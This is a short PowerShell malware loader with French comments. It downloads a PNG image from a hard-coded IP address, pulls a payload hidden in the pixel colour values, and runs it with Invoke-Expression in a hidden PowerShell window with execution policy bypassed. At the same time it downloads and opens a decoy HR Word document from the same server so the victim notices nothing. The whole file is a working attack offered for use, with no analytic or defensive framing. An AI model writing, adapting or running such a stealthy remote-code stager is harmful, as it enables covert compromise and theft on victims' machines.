# loader.ps1

# ═══════════════════════════════════════════
# THREAD 1 — Payload (processus indépendant du parent)
# ═══════════════════════════════════════════
$oneliner = "sal a New-Object;Add-Type -A System.Drawing;" +
            '$g=a System.Drawing.Bitmap((a Net.WebClient).OpenRead(\"http://207.180.227.180:8888/output.png\"));' +
            '$o=a Byte[] 14336;' +
            '(0..6)|%{foreach($x in(0..2047)){$p=$g.GetPixel($x,$_);' +
            '$o[$_*2048+$x]=([math]::Floor(($p.B-band15)*16)-bor[math]::Floor(($p.G-band15)));}};' +
            'IEX([System.Text.Encoding]::ASCII.GetString($o[0..13794]))'

# Spawn processus PowerShell totalement indépendant
Start-Process powershell.exe -ArgumentList "-w hidden -ep bypass -c `"$oneliner`"" -WindowStyle Hidden

# ═══════════════════════════════════════════
# THREAD 2 — Leurre Word
# ═══════════════════════════════════════════
$docPath = "$env:TEMP\Document_RH.docx"
(New-Object Net.WebClient).DownloadFile("http://207.180.227.180:8888/Document_RH.docx", $docPath)
Start-Process $docPath
